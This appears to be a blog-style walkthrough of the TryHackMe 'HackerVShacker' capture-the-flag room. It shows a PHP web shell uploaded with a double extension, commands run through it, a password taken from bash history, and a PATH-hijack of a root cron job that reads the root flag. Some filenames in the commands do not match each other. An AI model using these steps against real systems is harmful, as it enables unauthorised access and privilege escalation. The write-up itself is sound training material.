# HackerVShacker Walkthrough

## Intro

Welcome to the HackerVShacker challenge, here is the link to the official [room](http://tryhackme.com/room/hackervshacker) on TryHackMe.
This is an easy web exploitation and privilege escalation challenge, where you are tasked to stop another hacker who has taken control of the target system and will have some sloppy strategies in place to try and block you.

Let's begin!

<br/>
<br/>

## The Challenge
We can start wit ha port scan of our target:
```bash
 rustscan -a 10.80.164.203 -r 0-65535  --ulimit 5000 -- -sV -sC
```

In a couple of seconds we find 2 open ports:
- port 22 running SSH
- port 80 an Apache HTTP server with the title "ndustry Leading Infosec Recruitment"

Let's start by visiting the website in our browser at `http://TARGET_IP`.
Viweing the homepage source code we can spot 2 comments in the code:
```html
<!-- seriously, we need to fire that stupid developer intern -->
<!-- im no security expert - thats what we have a stable of nerds for - but isn't /cvs on the public website a privacy risk? -->
```

The first comment is just funny, but the second one hints us to an exposed diectory called `/csv` we can try to visit it at `http://TARGET_IP/cvs` and we get a message saying that dierctory listing is disabled.

On the homepage we can also find a form to upload a CV, if we click on the upload button we land on `/upload.php` but we get the hacker's message saying "Hacked! If you dont want me to upload my shell, do better at filtering!", inspecting the page source code we find the upload page has infact been destroyed, all code has been commented out:
```php
<!--eriously, dumb stuff:

$target_dir = "cvs/";
$target_file = $target_dir . basename($_FILES["fileToUpload"]["name"]);

if (!strpos($target_file, ".pdf")) {
  echo "Only PDF CVs are accepted.";
} else if (file_exists($target_file)) {
  echo "This CV has already been uploaded!";
} else if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $target_file)) {
  echo "Success! We will get back to you.";
} else {
  echo "Something went wrong :|";
}
-->
```

Going on analyzing the website we can do a directory scan in the background:
```bash
gobuster dir -u http://10.80.164.203/  -w /usr/share/SecLists/Discovery/Web-Content/common.txt 
```

```
/css                  (Status: 301) [Size: 312] [--> http://10.80.164.203/css/]
/cvs                  (Status: 301) [Size: 312] [--> http://10.80.164.203/cvs/]
/dist                 (Status: 301) [Size: 313] [--> http://10.80.164.203/dist/]
/images               (Status: 301) [Size: 315] [--> http://10.80.164.203/images/]
/index.html           (Status: 200) [Size: 3413]
/server-status        (Status: 403) [Size: 278]
```

<br/>

### Web Shell
Looking at the code on the upload page looks like we can upload any file we wont as long as it has a `.pdf` extension, we can use the trick of the double extension to pass a php shell.
Then since our cv/shell will be saved into `/cvs` we can call it to run the shell.

Let's prepare the web shell:
```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php.pdf
```

Now on the hompage click on "choose file" and select the shell with the file picker.
Next we should be able to execute commands via our web shell with:
```bash
curl http://10.80.164.203/cvs/shell.pdf.php?cmd=id
```

This way we can run `ls` to list current users in the homedir and find "lachlan", in this user homedir we can find also the first flag file:
```bash
curl http://10.80.164.203/cvs/shell.pdf.php?cmd=cat+/home/lachlan/user.txt
```

--> ==REDACTED==

<br/>

### SSH Login
Looking for other interesting files we might get a quick win looking at the bash history:
```bash
curl http://10.80.164.203/cvs/shell.pdf.php?cmd=cat+/home/lachlan/.bash_history
```

And here we get:
```bash
./cve.sh
./cve-patch.sh
vi /etc/cron.d/persistence
echo -e "dHY5pzmNYoETv7SUaY\nthisis---REDACTED---\nthisist---REDACTED---" | passwd
ls -sf /dev/null /home/lachlan/.bash_history
```

And just like that we can see the hacker changed the password of our user, but he was sloppy and left it in the bash history, this mean we can now ssh into the target machine with the new password  `thisis---REDACTED---` as the user.
```bash
ssh lachlan@IP
```

Now that we have access to the machine we just need to find a way to escalate our privileges.
But something funny happens, after a bunch of sencods in our SSH session it gets automatcally closed with the message "nope", this is the hacker automated script trying to block our access.

Not a big deal since we still have our web shell, let's investigate the process killing our connection:
```bash
curl http://10.80.164.203/cvs/shell.pdf.php?cmd=ps+aux+|+grep+kill
```

Here we can see it:
```bash
root        5885  0.0  0.0   2608   592 ?        Ss   17:20   0:00 /bin/sh -c /bin/sleep 51 && for f in `/bin/ls /dev/pts`; do /usr/bin/echo nope > /dev/pts/$f && pkill -9 -t pts/$f; done
```

The process is runned as root and it kills our shell and prints nope.

> [!INFO] Info
> For your knowledge we could also use SSH to run commands without having an SSH perisstent session by passing the commands to execute directly like:
> ```bash
> ssh lachlan@IP whoami
> ```

Anyway let's get more info about the killing script
```bash
curl http://10.80.164.203/cvs/shell.pdf.php?cmd=cat+/etc/cron.d/persistence
```

We can see that it actually run sas root every 10 seconds:
```bash
PATH=/home/lachlan/bin:/bin:/usr/bin
# * * * * * root backup.sh
* * * * * root /bin/sleep 1  && for f in `/bin/ls /dev/pts`; do /usr/bin/echo nope > /dev/pts/$f && pkill -9 -t pts/$f; done
* * * * * root /bin/sleep 11 && for f in `/bin/ls /dev/pts`; do /usr/bin/echo nope > /dev/pts/$f && pkill -9 -t pts/$f; done
* * * * * root /bin/sleep 21 && for f in `/bin/ls /dev/pts`; do /usr/bin/echo nope > /dev/pts/$f && pkill -9 -t pts/$f; done
* * * * * root /bin/sleep 31 && for f in `/bin/ls /dev/pts`; do /usr/bin/echo nope > /dev/pts/$f && pkill -9 -t pts/$f; done
* * * * * root /bin/sleep 41 && for f in `/bin/ls /dev/pts`; do /usr/bin/echo nope > /dev/pts/$f && pkill -9 -t pts/$f; done
* * * * * root /bin/sleep 51 && for f in `/bin/ls /dev/pts`; do /usr/bin/echo nope > /dev/pts/$f && pkill -9 -t pts/$f; done
```

But thre is also a backup.sh one which is commented out.

<br/>

### Getting the Root's Flag
Looking at the persistance script we can spot a major hole left by the attacker, in the first line it set a custom path, putting the user's home bin directory  at first and later on not spcifing the full path for `pkill`.
Checking the directory permissions we can see:
```bash
drwxr-xr-x 2 lachlan lachlan 4096 May  5  2022 bin
```

This means we have full access to it and can edit whatever is inside, and since `pkill` has no full path declared we can make our own pkill in this directory and it will be the one executed by the script. This type of attack is called a *PATH Hijacking* since we leverage a different PATH variable declaration than the default one (already done by the hacker) and provide our own binary to execute (our job to do).

Now we have to decide what our `pkill` will have to do, here since we are in a CTF and the root flag is the last flag, my only goal is to get the flag.
Since the cronjob is being run as root we can make our script read the root flag, copy it into an user accessible file, then we will need to change permissions to allow the user to actually read it.

To do a one lineer we can put everything inside an `echo` that will print the conntent in the new `pkill` file, finally we will need to make our script executable. Here i have used `;` as it ensures the previous command was executed before proceding, this will avoid stupid errors.
```bash
echo "cat /root/root.txt > /home/lachlan/root.txt; chown lanchlan:lanchlan /home/lachlan/root.txt" > /home/lachlan/bin/pkill; chmod +x /home/lachlan/bin/pkill
```

To actually run this one liner chose the option you prefer, either via our web shell, where you will have to put `+` at the place of every space, or via direct ssh command execution, in this case you will need another set of `''` to wrap the whole line or the best one just ssh in and be quick to paste it inside.

The last method would probaly be the best one since we will then need to read the root file, and since `pkill` has been substituted the hacker cannot kick us off anymore (will only still get the "nope" message unless you include a command stopo delete that one too).

Wait 10 seconds and then you will find `root.txt` readable in the user's homedir:
```bash
cat ~/root.txt 
```

--> REDACTED

<br/>
<br/>

Congratulations, you have successfully found the holes left behing by the sloppy hacker, stopped his ssh session killing script and restored the system.

Hope you had fun following along and completing the challenge.

Catch you in the next CTF 😃 !
